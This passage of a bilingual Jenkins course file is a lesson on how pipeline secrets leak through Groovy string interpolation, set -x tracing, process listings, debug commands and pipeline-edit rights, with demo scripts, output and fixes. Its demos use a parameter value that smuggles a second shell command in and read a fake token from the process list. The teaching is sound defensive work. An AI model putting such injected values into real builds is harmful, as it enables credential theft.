  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">SSH Agent plugin</span><span class="lc-sub">Step sshagent và máy agent cần có gì.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov security update (2021)</span><span class="lc-sub">Thông báo chính thức về script tải lên bị sửa.</span></span>
</a>
</div>
`,
    },
    {
      title: "4.3 — How secrets leak in Jenkins: echo, Groovy string interpolation, build logs, the script console|||4.3 — Bí mật rò thế nào trong Jenkins: echo, nội suy chuỗi Groovy, log build, script console",
      slug: "jgc-4-3-ro-ri",
      type: "LESSON",
      isFreePreview: true,
      description: "Bốn đường rò bí mật riêng của Jenkins (nháy kép Groovy, set -x, ghi ra ngoài log, Script Console), cách tìm xem đã lộ ở đâu và thứ tự thu hồi.",
      // tiêu đề Gemini đề xuất (chưa dùng): 4.3 — How Jenkins secrets leak: echo, Groovy interpolation, logs, script console|||4.3 — Bí mật rò thế nào trong Jenkins: echo, nội suy Groovy, log build, script console
      content: `${SL('jgc-04-3')}
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Lesson 4.3 · How secrets leak</span>
<h2>One quote mark, one tracing flag and one admin permission: three ways a secret leaves Jenkins even when the credential was stored correctly</h2>
<p class="lead">This lesson answers: why <code>sh "…"</code> and <code>sh '…'</code> are worlds apart, what <code>set -x</code> (command tracing) prints, what someone with the Script Console (a box that runs code inside Jenkins) can reach, and what to do, in which order, once a secret has leaked. Afterwards you can review a Jenkinsfile, find which builds printed a secret, and state a revocation plan.</p>

<p>First-week internship scene: you are asked to "fix the failing API stage". You add a few debug lines, the build turns green, everyone is happy. Two days later your mentor asks why the database password is in the Console Output (the build log screen). You never wrote an <code>echo</code> of the password. The shell printed it.</p>

<h3>Connecting to earlier lessons</h3>
<p>Recall from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">lesson 4.2</a>: a credential (a secret record in the Jenkins store) is borrowed with <code>withCredentials</code> and lives only inside the block; the value of a secret variable shows as <code>****</code>, while the <em>contents</em> of a secret file are not masked.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a> and <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Web Security 7.3</a>: log masking is a string replacement on the way to the log, not a fence; transformed values, files and network requests get through. This lesson does not prove it again, it walks the four leak paths that are specific to Jenkins.</p></div>
<p>One picture for the whole lesson: you dispatch for a taxi company and the secret is <strong>a customer's gate code</strong>. Double quotes: you read the code aloud over the radio to the driver. Single quotes: you say "the code is in the envelope in your car, open it yourself". <code>set -x</code> is a driver who narrates everything they do. The Script Console is the key to the dispatch room: whoever gets in can open every envelope.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Path 1</span><span class="lz-v">Groovy pastes the value into the script text (double quotes): open to command injection, and Jenkins warns</span></div>
<div class="lz-layer"><span class="lz-k">Path 2</span><span class="lz-v">The shell prints it: <code>set -x</code>, <code>env</code>, error messages, debug commands</span></div>
<div class="lz-layer"><span class="lz-k">Path 3</span><span class="lz-v">Outside the log: workspace files, artifacts, test reports, network requests</span></div>
<div class="lz-layer"><span class="lz-k">Path 4</span><span class="lz-v">Rights: editing the pipeline, Script Console, the JENKINS_HOME disk, backups</span></div>
</div>

<h3>Two kinds of quotes: who fills in the variable, Groovy or the shell?</h3>
<p>A Jenkinsfile is written in <strong>Groovy</strong> (a language that runs on the Java virtual machine). The <code>sh</code> step takes a string and hands it to a shell (the program that runs commands) on the agent (the build machine). In Groovy:</p>
<table>
<thead><tr><th>How it is written</th><th>Who replaces <code>&#36;{X}</code></th><th>What the shell receives</th></tr></thead>
<tbody>
<tr><td><code>'…'</code> or <code>'''…'''</code></td><td>Groovy leaves it; the shell replaces it at run time</td><td>The variable name</td></tr>
<tr><td><code>"…"</code> or <code>"""…"""</code></td><td>Groovy replaces it <strong>first</strong> (string interpolation: pasting a value into a string)</td><td>The real value, as if you had typed it</td></tr>
</tbody>
</table>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Controller reads the Jenkinsfile</span><span class="lz-d">Double quotes: the value is pasted into the string right here.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">String goes to the agent</span><span class="lz-d">Double quotes: it carries the secret. Single quotes: only the variable name.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Shell parses the string</span><span class="lz-d">Every pasted character (including ;) is read as shell syntax.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Program runs</span><span class="lz-d">With either quote style, an external program such as curl gets the real value as an argument, which ps can read.</span></div>
</div>
<p>Here is <code>Jenkinsfile.ro-ri</code> ("leaky") with both styles. Lines A and B use a secret; lines C and D use a parameter typed by whoever presses Build:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  parameters {
    string(name: 'GHI_CHU', defaultValue: 'phat hanh', description: 'Ghi chu cho lan deploy')
  }
  stages {
    stage('Goi API') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          // A: Groovy pastes the value into the command (double quotes)
          sh "curl -sS -H 'Authorization: Bearer &#36;{API_TOKEN}' http://127.0.0.1:20410/a"
          // B: the shell reads the variable itself (single quotes)
          sh 'curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/b'
          // C: a parameter typed by whoever presses Build, pasted into the command
          sh "echo ghi-chu: &#36;{params.GHI_CHU}"
          // D: same parameter, read through an environment variable
          sh 'echo "ghi-chu: $GHI_CHU"'
        }
      }
    }
  }
}</code></pre>
<p>(Not run in this lesson — the authoring machine has no Jenkins or Groovy.) To make it visible, <code>01-nhay.mjs</code> reads that very file, plays Groovy (only the <code>&#36;{…}</code> replacement), then hands the string to a real bash. <code>curl</code> is replaced by a function that just prints the argument it receives. You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (Node 22 or later; macOS, Linux, or WSL on Windows). Create <code>jgc-lab/b43</code> and save both files there:</p>
<pre><code class="language-javascript">// SIMULATED Groovy interpolation. The shell running the command is REAL.
import fs from 'node:fs';
import crypto from 'node:crypto';
import { execFileSync } from 'node:child_process';

const jf = fs.readFileSync(new URL('Jenkinsfile.ro-ri', import.meta.url), 'utf8');
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // fake secret
// what the person pressing Build types into GHI_CHU (harmless, but has a ;)
const ghiChu = 'v1; echo LENH-LA-DA-CHAY';
const env = { PATH: process.env.PATH, API_TOKEN: token, GHI_CHU: ghiChu };
const bien = { API_TOKEN: token, 'params.GHI_CHU': ghiChu };

// every one-line sh command in the Jenkinsfile, with its quote type
const lenh = [...jf.matchAll(/^&#92;s*sh (["'])(.*)&#92;1$/gm)].map((m) =&gt; ({ nhay: m[1], chu: m[2] }));

// double quotes: Groovy replaces &#36;{name} BEFORE the shell sees it. Single quotes: text untouched.
const groovy = ({ nhay, chu }) =&gt;
  nhay === '"' ? chu.replace(/&#92;$&#92;{([&#92;w.]+)&#92;}/g, (_, ten) =&gt; bien[ten]) : chu;

// replace curl with printf to only LOOK at what curl would receive, no network
const nhinCurl = 'curl() { printf "    curl nhận: %s&#92;&#92;n" "$3"; }&#92;n';

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trang Using a Jenkinsfile, mục String interpolation');
lenh.forEach((l, i) =&gt; {
  const giaoCho = groovy(l);
  console.log(&#96;[&#36;{'ABCD'[i]}] nháy &#36;{l.nhay === '"' ? 'KÉP' : 'ĐƠN'}&#96;);
  console.log(&#96;  chuỗi giao cho agent chứa token thật: &#36;{giaoCho.includes(token) ? 'CÓ' : 'không'}&#96;);
  console.log(&#96;  chuỗi giao cho agent: &#36;{giaoCho.replaceAll(token, '&lt;TOKEN THẬT&gt;')}&#96;);
  const ra = execFileSync('bash', ['-c', nhinCurl + giaoCho], { env, encoding: 'utf8' });
  console.log('  shell chạy ra:');
  process.stdout.write(ra.replaceAll(token, '&lt;TOKEN THẬT&gt;').replace(/^(?!    )(?=.)/gm, '    '));
});</code></pre>
<p>Run <code>node 01-nhay.mjs</code>. Real output on the authoring machine (the program prints Vietnamese labels: <code>nháy KÉP</code> = double quotes, <code>nháy ĐƠN</code> = single quotes, <code>CÓ</code> = yes, <code>không</code> = no, <code>chuỗi giao cho agent</code> = string handed to the agent):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo trang Using a Jenkinsfile, mục String interpolation
[A] nháy KÉP
  chuỗi giao cho agent chứa token thật: CÓ
  chuỗi giao cho agent: curl -sS -H 'Authorization: Bearer &lt;TOKEN THẬT&gt;' http://127.0.0.1:20410/a
  shell chạy ra:
    curl nhận: Authorization: Bearer &lt;TOKEN THẬT&gt;
[B] nháy ĐƠN
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: curl -sS -H "Authorization: Bearer $API_TOKEN" http://127.0.0.1:20410/b
  shell chạy ra:
    curl nhận: Authorization: Bearer &lt;TOKEN THẬT&gt;
[C] nháy KÉP
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: echo ghi-chu: v1; echo LENH-LA-DA-CHAY
  shell chạy ra:
    ghi-chu: v1
    LENH-LA-DA-CHAY
[D] nháy ĐƠN
  chuỗi giao cho agent chứa token thật: không
  chuỗi giao cho agent: echo "ghi-chu: $GHI_CHU"
  shell chạy ra:
    ghi-chu: v1; echo LENH-LA-DA-CHAY</div>
<p>Block by block:</p>
<ul>
<li><strong>A and B give curl exactly the same header.</strong> That is why people think they are equivalent. The difference is in the middle: only A hands the agent a string that already contains the token. At the far end there is no difference: in both, <code>curl</code> has the token on its command line.</li>
<li><strong>C is command injection</strong> (data being read as a command). No secret is on that line, yet whoever typed into the <code>GHI_CHU</code> box ran their own <code>echo</code> on the agent, inside the block that holds the token.</li>
<li><strong>D prints the text as is</strong>, <code>;</code> included. A shell reading a variable's <em>value</em> inside shell double quotes does not treat it as syntax.</li>
</ul>
<p>The simulation <strong>keeps</strong> one rule from the documentation: double quotes interpolate first, single quotes do not. It <strong>ignores</strong>: all other Groovy syntax (<code>&#36;X</code> without braces, expressions in braces, escapes), Jenkins' log masker and its warning.</p>
<div class="callout danger"><p><strong>The attacker's angle.</strong> No right to edit the Jenkinsfile is needed. Controlling one interpolated value is enough: a parameter box, a branch name, a pull request title. If that value is a command that sends the environment out, and the line sits inside <code>withCredentials</code>, the token is gone. Defence: never interpolate into <code>sh</code>; read through environment variables like line D; check parameter values against an allow list (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>).</p></div>

<h3>See it yourself: the process list</h3>
<p>The first reason the Jenkins documentation gives for never interpolating secrets: the value ends up in <em>process arguments</em>, and process listing tools such as <code>ps</code> show arguments. But read the scope carefully, because single quotes do <strong>not</strong> hide the value from <code>ps</code> once an external program receives it:</p>
<table>
<thead><tr><th></th><th>A: double quotes</th><th>B: single quotes</th><th>Fixed: <code>printf … | curl -K -</code></th></tr></thead>
<tbody>
<tr><td>Text of the script on the agent</td><td>Contains the token</td><td>Contains only <code>&#36;API_TOKEN</code></td><td>Contains only <code>&#36;API_TOKEN</code></td></tr>
<tr><td>Arguments of <code>curl</code></td><td><strong>Contain the token</strong></td><td><strong>Contain the token</strong></td><td>No token (it arrives on stdin)</td></tr>
<tr><td>Command injection through the pasted value, Jenkins warning</td><td>Yes</td><td>No</td><td>No</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>With an external program such as <code>curl</code>, both A and B expose the argument.</strong> To avoid that, hand the secret over through standard input or a tightly permissioned config file. What double quotes certainly add is that Groovy pastes the value into the <em>script text</em>, which brings command injection and the warning. The <code>sh</code> step writes that text to a file on the agent and runs the file; it does not pass it as a <code>bash -c "…"</code> argument.</p></div>
<p>So the demo below is <strong>not</strong> a copy of Jenkins and not a comparison of lines A and B. It only shows "value already pasted into a string" against "variable name", measured on the arguments of <code>bash -c</code>. The process list part runs for real. Save <code>cau-hinh-ps.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# A long-running command given the secret two ways. $1 = "doi-so" or "bien".
set -eu
if [ "$1" = "doi-so" ]; then
  # pasted string: the value is INSIDE the argument of bash -c
  bash -c "sleep 2; : Bearer-$API_TOKEN"
else
  # variable name: the argument of bash -c holds only the NAME
  bash -c 'sleep 2; : Bearer-$API_TOKEN'
fi</code></pre>
<p>and <code>02-ps.mjs</code>, which plays "someone else on the same machine" (<code>doi-so</code> = as argument, <code>bien</code> = as variable):</p>
<pre><code class="language-javascript">// REAL run: one process reads the process list (ps) while the command is running.
import crypto from 'node:crypto';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const script = fileURLToPath(new URL('cau-hinh-ps.sh', import.meta.url));
const token = 'gia-' + crypto.randomBytes(8).toString('hex'); // fake secret
const env = { PATH: process.env.PATH, API_TOKEN: token };

for (const kieu of ['doi-so', 'bien']) {
  const p = spawn('bash', [script, kieu], { env, stdio: 'ignore' });
  const xong = new Promise((ok) =&gt; p.on('close', ok));
  await new Promise((ok) =&gt; setTimeout(ok, 500));
  // look only at the CHILD processes of this script
  const ds = execFileSync('ps', ['-A', '-ww', '-o', 'ppid=,command='], { encoding: 'utf8' })
    .split('&#92;n')
    .map((d) =&gt; d.trim().match(/^(&#92;d+)&#92;s+(.*)$/))
    .filter((m) =&gt; m &amp;&amp; Number(m[1]) === p.pid)
    .map((m) =&gt; m[2]);
  console.log(&#96;== kiểu &#36;{kieu}&#96;);
  for (const d of ds) console.log('  ps thấy: ' + d.replaceAll(token, '&lt;TOKEN THẬT&gt;'));
  console.log(&#96;  token lộ trong danh sách tiến trình: &#36;{ds.join().includes(token) ? 'CÓ' : 'KHÔNG'}&#96;);
  await xong;
}</code></pre>
<p>Output of one run on the authoring machine (macOS arm64, Node 26.8.1):</p>
<div class="out">== kiểu doi-so
  ps thấy: bash -c sleep 2; : Bearer-&lt;TOKEN THẬT&gt;
  token lộ trong danh sách tiến trình: CÓ
== kiểu bien
  ps thấy: bash -c sleep 2; : Bearer-$API_TOKEN
  token lộ trong danh sách tiến trình: KHÔNG</div>
<p>Jenkins' masker only works on text going into the log. It cannot rewrite the operating system's process table. On a shared agent with several executors (slots for parallel builds), another team's build running at the same time may see it. Who can read whose arguments depends on operating system settings, but do not bet on that.</p>

<h3>The warning Jenkins prints, and why not to rely on it alone</h3>
<p>According to the Pipeline plugin source (<code>DSL.java</code> in workflow-cps), when an interpolated string contains the value of a secret variable, the log gets a warning like this (the text below is copied from the source, it is <strong>not</strong> output from this lesson; the parts in <code>&lt;…&gt;</code> are filled in by Jenkins):</p>
<pre><code class="language-text">Warning: A secret was passed to "&lt;step name&gt;" using Groovy String interpolation, which is insecure.
		 Affected argument(s) used the following variable(s): &lt;variable names&gt;
		 See https://jenkins.io/redirect/groovy-string-interpolation for details.</code></pre>
<ul>
<li>By default it is only a <strong>warning</strong>: the build keeps running and stays green.</li>
<li>An administrator can change the mode with the Java system property <code>org.jenkinsci.plugins.workflow.cps.DSL.UNSAFE_GROOVY_INTERPOLATION</code>: <code>warn</code> (default), <code>fail</code> (break the build), <code>ignore</code> (silent).</li>
<li>It only recognises values of <strong>bound credentials</strong>. Line C above (injection through a parameter) does not trigger it.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — "the log shows ****, so double quotes are fine too".</strong> Lines A and B both produce <code>****</code> in the log, so the log cannot tell them apart. The string in A already held the token before it reached the shell. And switching to B is not the end either: <code>curl</code> still gets the token as an argument. Avoid it by reviewing the <em>code</em>, not the log; fix the warning above, do not switch it off.</p></div>

<h3>The right way to write it</h3>
<p><code>Jenkinsfile.da-sua</code> ("fixed"): triple single quotes, tracing off, and the header fed to <code>curl</code> through standard input (<code>-K -</code>: read configuration from stdin) so the token is not on <code>curl</code>'s command line:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  parameters {
    string(name: 'GHI_CHU', defaultValue: 'phat hanh', description: 'Ghi chu cho lan deploy')
  }
  stages {
    stage('Goi API') {
      steps {
        withCredentials([string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN')]) {
          sh '''
            set +x
            printf 'header = "Authorization: Bearer %s"&#92;&#92;n' "$API_TOKEN" |
              curl -sS -K - http://127.0.0.1:20410/a
          '''
          sh 'echo "ghi-chu: $GHI_CHU"'
        }
      }
    }
  }
}</code></pre>
<ul>
<li>Single quotes alone are <strong>not enough</strong> for the process table: in line B, once the shell has replaced the variable, <code>curl</code> still receives the token as an argument. <code>printf</code> is a shell built-in, so it spawns no separate process; the token travels through a pipe into <code>curl</code>.</li>
<li><code>&#92;&#92;n</code> in Groovy makes the shell receive <code>&#92;n</code>: Groovy single-quoted strings still process escapes.</li>
<li>The shell variable needs quotes (<code>"&#36;API_TOKEN"</code>). Those are <em>shell</em> double quotes inside <em>Groovy</em> single quotes. Two different layers.</li>
</ul>
<p>The Jenkinsfile is not run here (no Jenkins on the authoring machine), but the body of the <code>sh</code> step can be. <code>08-kiem.mjs</code> checks the scripts with <strong>shellcheck</strong> (a shell linter, install it from its official page), then runs that body with a fake token against a local server. Run it after creating all the files of this lesson (it also reads <code>quyen.yaml</code> and the two scripts from a later section; needs <code>npm install js-yaml@4</code> in <code>b43</code>):</p>
<pre><code class="language-javascript">// REAL run: shellcheck on the lesson's scripts and on the sh body of Jenkinsfile.da-sua; re-read the YAML.
import fs from 'node:fs';
import yaml from 'js-yaml';
import http from 'node:http';
import { spawnSync, spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const thuMuc = fileURLToPath(new URL('.', import.meta.url));
const soat = (ten, args, input) =&gt; {
  const r = spawnSync('shellcheck', ['-f', 'gcc', ...args], { cwd: thuMuc, encoding: 'utf8', input });
  console.log(&#96;shellcheck &#36;{ten}: mã thoát &#36;{r.status}&#96;);
  if (r.stdout.trim()) console.log(r.stdout.trimEnd().replace(/^/gm, '  '));
};
const d = yaml.load(fs.readFileSync(new URL('quyen.yaml', import.meta.url), 'utf8'));
console.log(&#96;quyen.yaml đọc được, khoá cấp cao: &#36;{Object.keys(d).join(', ')}&#96;);
// ENV_FILE, API_TOKEN are set by Jenkins: silence SC2154; SC1090: the sourced file exists only at run time
for (const t of ['nap-env.sh', 'nap-env-tat.sh']) soat(t, ['-s', 'sh', '-e', 'SC2154,SC1090', t]);
soat('cau-hinh-ps.sh', ['-e', 'SC2154,SC2016', 'cau-hinh-ps.sh']);
const jf = fs.readFileSync(new URL('Jenkinsfile.da-sua', import.meta.url), 'utf8');
// Groovy turns &#92;&#92; in a ''' string into one &#92; before the shell sees it
const than = jf.match(/sh '''&#92;n([&#92;s&#92;S]*?)'''/)[1].replace(/&#92;&#92;&#92;&#92;/g, '&#92;&#92;');
soat('thân sh của Jenkinsfile.da-sua', ['-s', 'sh', '-e', 'SC2154', '-'], than);

// REALLY run that body with a fake token against a local server, check the token arrives
let nhan = "";
const may = http.createServer((req, res) =&gt; { nhan = req.headers.authorization ?? ""; res.end(); });
const hen = setTimeout(() =&gt; process.exit(1), 10000);
try {
  await new Promise((ok) =&gt; may.listen(20410, "127.0.0.1", ok));
  const p = spawn("sh", ["-xe", "-c", than], { env: { PATH: process.env.PATH, API_TOKEN: "gia-de-thu" } });
  let log = "";
  p.stdout.on("data", (x) =&gt; { log += x; });
  p.stderr.on("data", (x) =&gt; { log += x; });
  const ma = await new Promise((ok) =&gt; p.on("close", ok));
  console.log("chạy thân sh đã sửa: mã thoát " + ma);
  console.log("  máy chủ nhận đúng header: " + (nhan === "Bearer gia-de-thu" ? "CÓ" : "KHÔNG"));
  console.log("  token nằm trong log của shell: " + (log.includes("gia-de-thu") ? "CÓ" : "KHÔNG"));
} finally {
  clearTimeout(hen);
  may.closeAllConnections();
  may.close();
}</code></pre>
<div class="out">quyen.yaml đọc được, khoá cấp cao: jenkins
shellcheck nap-env.sh: mã thoát 0
shellcheck nap-env-tat.sh: mã thoát 0
shellcheck cau-hinh-ps.sh: mã thoát 0
shellcheck thân sh của Jenkinsfile.da-sua: mã thoát 0
chạy thân sh đã sửa: mã thoát 0
  máy chủ nhận đúng header: CÓ
  token nằm trong log của shell: KHÔNG</div>

<h3>echo, env and the "just printing to be sure" moments</h3>
<p><code>echo "&#36;API_TOKEN"</code> inside <code>sh</code> shows <code>****</code>. Jenkins' own <code>echo</code> step written as <code>echo "&#36;{API_TOKEN}"</code> is interpolation into a step: the log is still masked, but Jenkins warns. The bigger danger is the variations around it:</p>
<table>
<thead><tr><th>Debug line</th><th>Risk</th><th>Use instead</th></tr></thead>
<tbody>
<tr><td>Printing a slice, reversing it, inserting characters between letters</td><td>It no longer matches the original string, so it is not masked</td><td><code>test -n "&#36;API_TOKEN" &amp;&amp; echo "da co token"</code></td></tr>
<tr><td><code>env</code> or <code>printenv</code> dumping everything</td><td>Variables you derived from a secret are printed as they are</td><td>Print only the non-sensitive variable you need</td></tr>
<tr><td><code>cat</code> on a config file, secret file, SSH key</td><td>File contents are not masked</td><td><code>test -s "&#36;ENV_FILE"</code>, or count the lines</td></tr>
<tr><td><code>curl -v</code> when an API returns an error</td><td>Prints request headers, including <code>Authorization</code></td><td>Print the status code only and discard the response body, which may hold sensitive data: <code>curl -sS -o /dev/null -w '%{http_code}' …</code></td></tr>
<tr><td>Writing a secret to a file, then <code>archiveArtifacts</code></td><td>The file is outside masking; anyone downloading the artifact reads it</td><td>Do not write it; if you must, delete it in <code>post</code> and never archive it</td></tr>
</tbody>
</table>
<p>Jenkins recognises a few more transformed forms of a value (depending on plugin version), but the official blog post "Limitations of Credentials Masking" is clear: masking is against <em>accidental</em> exposure, not against someone doing it on purpose. Do not design anything on "surely it gets masked".</p>

<h3>set -x: the shell narrates everything it does</h3>
<p><code>set -x</code> turns on <strong>xtrace</strong> (tracing): before running each command, the shell prints it <em>after variable replacement</em>, starting with <code>+</code>. What newcomers often miss: the <code>sh</code> step <strong>turns it on for you</strong>. According to the step documentation, a script without a <code>#!</code> line runs with the default shell and the <code>-xe</code> flags (<code>-e</code>: stop on error).</p>
<p>It hurts most with a <code>.env</code>-style secret file. Jenkins masks the file <em>path</em>; it does not treat each value inside as a secret. Loading the file with the dot command (<code>.</code>) while tracing prints every assignment. Save two scripts:</p>
<pre><code class="language-bash"># Step that loads a .env file then calls a service. ENV_FILE is set by Jenkins (file binding).
. "$ENV_FILE"
test -n "$DB_PASSWORD"
echo "da nap cau hinh"</code></pre>
<pre><code class="language-bash"># Same job, but tracing is turned OFF before touching the secret.
set +x
. "$ENV_FILE"
test -n "$DB_PASSWORD"
echo "da nap cau hinh"</code></pre>
<pre><code class="language-javascript">// The shell with -xe is REAL (the flags the sh step uses when there is no #! line).
// SIMULATED: a minimal log masker.
import fs from 'node:fs';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));
const thu = fs.mkdtempSync(day('tam-env-'));
const tepEnv = &#96;&#36;{thu}/labflow.env&#96;;
const matKhau = 'gia-' + crypto.randomBytes(8).toString('hex'); // fake secret
fs.writeFileSync(tepEnv, &#96;DB_USER=labflow&#92;nDB_PASSWORD=&#36;{matKhau}&#92;n&#96;, { mode: 0o600 });
// Jenkins masks the VARIABLE VALUE (the file path), not what is inside the file
const che = (chu) =&gt; chu.replaceAll(tepEnv, '****');

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — shell -xe là thật, bộ che chỉ thay giá trị của biến ENV_FILE');
  for (const tep of ['nap-env.sh', 'nap-env-tat.sh']) {
    const r = spawnSync('/bin/sh', ['-xe', day(tep)], {
      env: { PATH: process.env.PATH, ENV_FILE: tepEnv }, encoding: 'utf8' });
    const log = che(r.stderr + r.stdout);
    console.log(&#96;== sh -xe &#36;{tep}&#96;);
    process.stdout.write(log.replaceAll(matKhau, '&lt;MẬT KHẨU THẬT&gt;').replace(/^(?=.)/gm, '  '));
    console.log(&#96;  mật khẩu nằm trong log: &#36;{log.includes(matKhau) ? 'CÓ' : 'KHÔNG'}&#96;);
  }
} finally {
  fs.rmSync(thu, { recursive: true, force: true });
}</code></pre>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — shell -xe là thật, bộ che chỉ thay giá trị của biến ENV_FILE
== sh -xe nap-env.sh
  + . ****
  ++ DB_USER=labflow
  ++ DB_PASSWORD=&lt;MẬT KHẨU THẬT&gt;
  + test -n &lt;MẬT KHẨU THẬT&gt;
  + echo 'da nap cau hinh'
  da nap cau hinh
  mật khẩu nằm trong log: CÓ
== sh -xe nap-env-tat.sh
  + set +x
  da nap cau hinh
  mật khẩu nằm trong log: KHÔNG</div>
<p>No <code>echo</code> ever touched the password, yet it appears twice: on the assignment and on the <code>test</code> command (<code>&lt;MẬT KHẨU THẬT&gt;</code> = the real password). One <code>set +x</code> stops both. On Linux where <code>sh</code> is <code>dash</code>, the number of <code>+</code> signs and the quoting in the trace may differ from the authoring machine (macOS).</p>
<p>The simulation <strong>keeps</strong>: the <code>-xe</code> flags, a real shell, masking by variable value. It <strong>ignores</strong>: Jenkins' real temporary file and the plugin's other masked forms.</p>
<div class="callout warn"><p><strong>Three things about <code>set +x</code>.</strong> (1) Put it <em>before</em> the first line that touches a secret; each <code>sh</code> step is a new shell, so repeat it in every step. (2) It only stops tracing, not <code>echo</code>, program error messages or <code>curl -v</code>. (3) A script calling another script: a child with its own <code>set -x</code>, or run with <code>bash -x</code>, turns tracing back on.</p></div>

<h3>Screening a Jenkinsfile before review</h3>
<p>A simple text search catches the most common mistake. Save <code>04-soi.mjs</code> (next to the two Jenkinsfiles):</p>
<pre><code class="language-javascript">// REAL run: screen a Jenkinsfile for suspicious lines before review. A text search, not a Groovy parser.
import fs from 'node:fs';

const tep = process.argv.slice(2);
for (const t of tep.length ? tep : ['Jenkinsfile.ro-ri', 'Jenkinsfile.da-sua']) {
  const dong = fs.readFileSync(new URL(t, new URL('.', import.meta.url)), 'utf8').split('&#92;n');
  // variable names bound by withCredentials
  const biMat = [...dong.join('&#92;n').matchAll(/&#92;w*[vV]ariable:&#92;s*'(&#92;w+)'/g)].map((m) =&gt; m[1]);
  console.log(&#96;== &#36;{t} (biến bí mật: &#36;{biMat.join(', ') || 'không có'})&#96;);
  let n = 0;
  dong.forEach((d, i) =&gt; {
    // also matches named arguments placed first: sh(returnStdout: true, script: "…")
    const m = d.match(/&#92;b(?:sh|bat|powershell)&#92;b&#92;s*&#92;(?&#92;s*(?:(?:&#92;w+:&#92;s*(?:'[^']*'|"[^"]*"|&#92;w+)&#92;s*,&#92;s*)*script:&#92;s*)?"(.*)/);
    if (!m || !m[1].includes('$')) return;
    const dungBiMat = biMat.filter((b) =&gt; new RegExp(&#96;&#92;&#92;$&#92;&#92;{?(env&#92;&#92;.)?&#36;{b}&#92;&#92;b&#96;).test(m[1]));
    const loai = dungBiMat.length ? &#96;LỘ BÍ MẬT (&#36;{dungBiMat.join(', ')})&#96; : 'CHÈN LỆNH (giá trị bị dán vào shell)';
    console.log(&#96;  dòng &#36;{i + 1}: &#36;{loai}&#96;);
    n++;
  });
  console.log(&#96;  số dòng phải sửa: &#36;{n}&#96;);
}</code></pre>
<p>(<code>LỘ BÍ MẬT</code> = secret exposed, <code>CHÈN LỆNH</code> = command injection, <code>số dòng phải sửa</code> = lines to fix.)</p>
<div class="out">== Jenkinsfile.ro-ri (biến bí mật: API_TOKEN)
  dòng 11: LỘ BÍ MẬT (API_TOKEN)
  dòng 15: CHÈN LỆNH (giá trị bị dán vào shell)
  số dòng phải sửa: 2
== Jenkinsfile.da-sua (biến bí mật: API_TOKEN)
  số dòng phải sửa: 0</div>
<p>The pattern also accepts the common one-line forms where other arguments come first, such as <code>sh(returnStdout: true, script: "…")</code> or <code>sh label: 'x', script: "…"</code>. The tool is still <strong>crude</strong>: it only looks at a string opened on the same line as <code>sh</code>, so it misses calls split over several lines, multi-line <code>"""</code> strings, strings built earlier in a Groovy variable, or shared libraries (pipeline code shared between repositories). It may also over-report when <code>&#92;&#36;X</code> is escaped for the shell. Use it to nudge a reviewer, never to declare a file "clean".</p>

<h3>No Administer needed: whoever can edit the pipeline can read its credentials</h3>
<p>This is the most basic leak path. A Jenkinsfile is code, and <code>withCredentials</code> hands the real value to whatever that code runs. So anyone who decides what the code does can use the value, and can read it by <em>transforming</em> it before printing so the masker no longer matches (or by sending it elsewhere). The official Jenkinsfile page puts it this way: a Pipeline that uses credentials can also disclose them, so do not let untrusted Pipeline jobs use trusted credentials.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Way in</span><span class="lz-t">Change what the job runs</span><span class="lz-d">Push a branch or open a PR that gets built, or use Replay (run an existing build again with an edited script, no commit).</span></div>
<div class="lz-step"><span class="lz-k">Borrow</span><span class="lz-t">Ask for the credential by ID</span><span class="lz-d">The edited script can name any credential ID the job is able to reach, not only the ones the old script used.</span></div>
<div class="lz-step"><span class="lz-k">Read</span><span class="lz-t">Get around masking</span><span class="lz-d">The transformed value does not match the original string, so it is not replaced by ****.</span></div>
</div>
<p>Example: an intern may edit the Jenkinsfile of the "unit test" job of LabFlow. If the production deploy key is a global credential, that test job can reach it too, although it never needed it. Put the key in the folder of the deploy job instead, and the test job outside that folder cannot ask for it.</p>
<p>Note that the Jenkinsfile is not the only door: a test script, <code>Makefile</code> or <code>package.json</code> that runs inside the <code>withCredentials</code> block sees the same environment variable.</p>
<table>
<thead><tr><th>Defence</th><th>What to do</th></tr></thead>
<tbody>
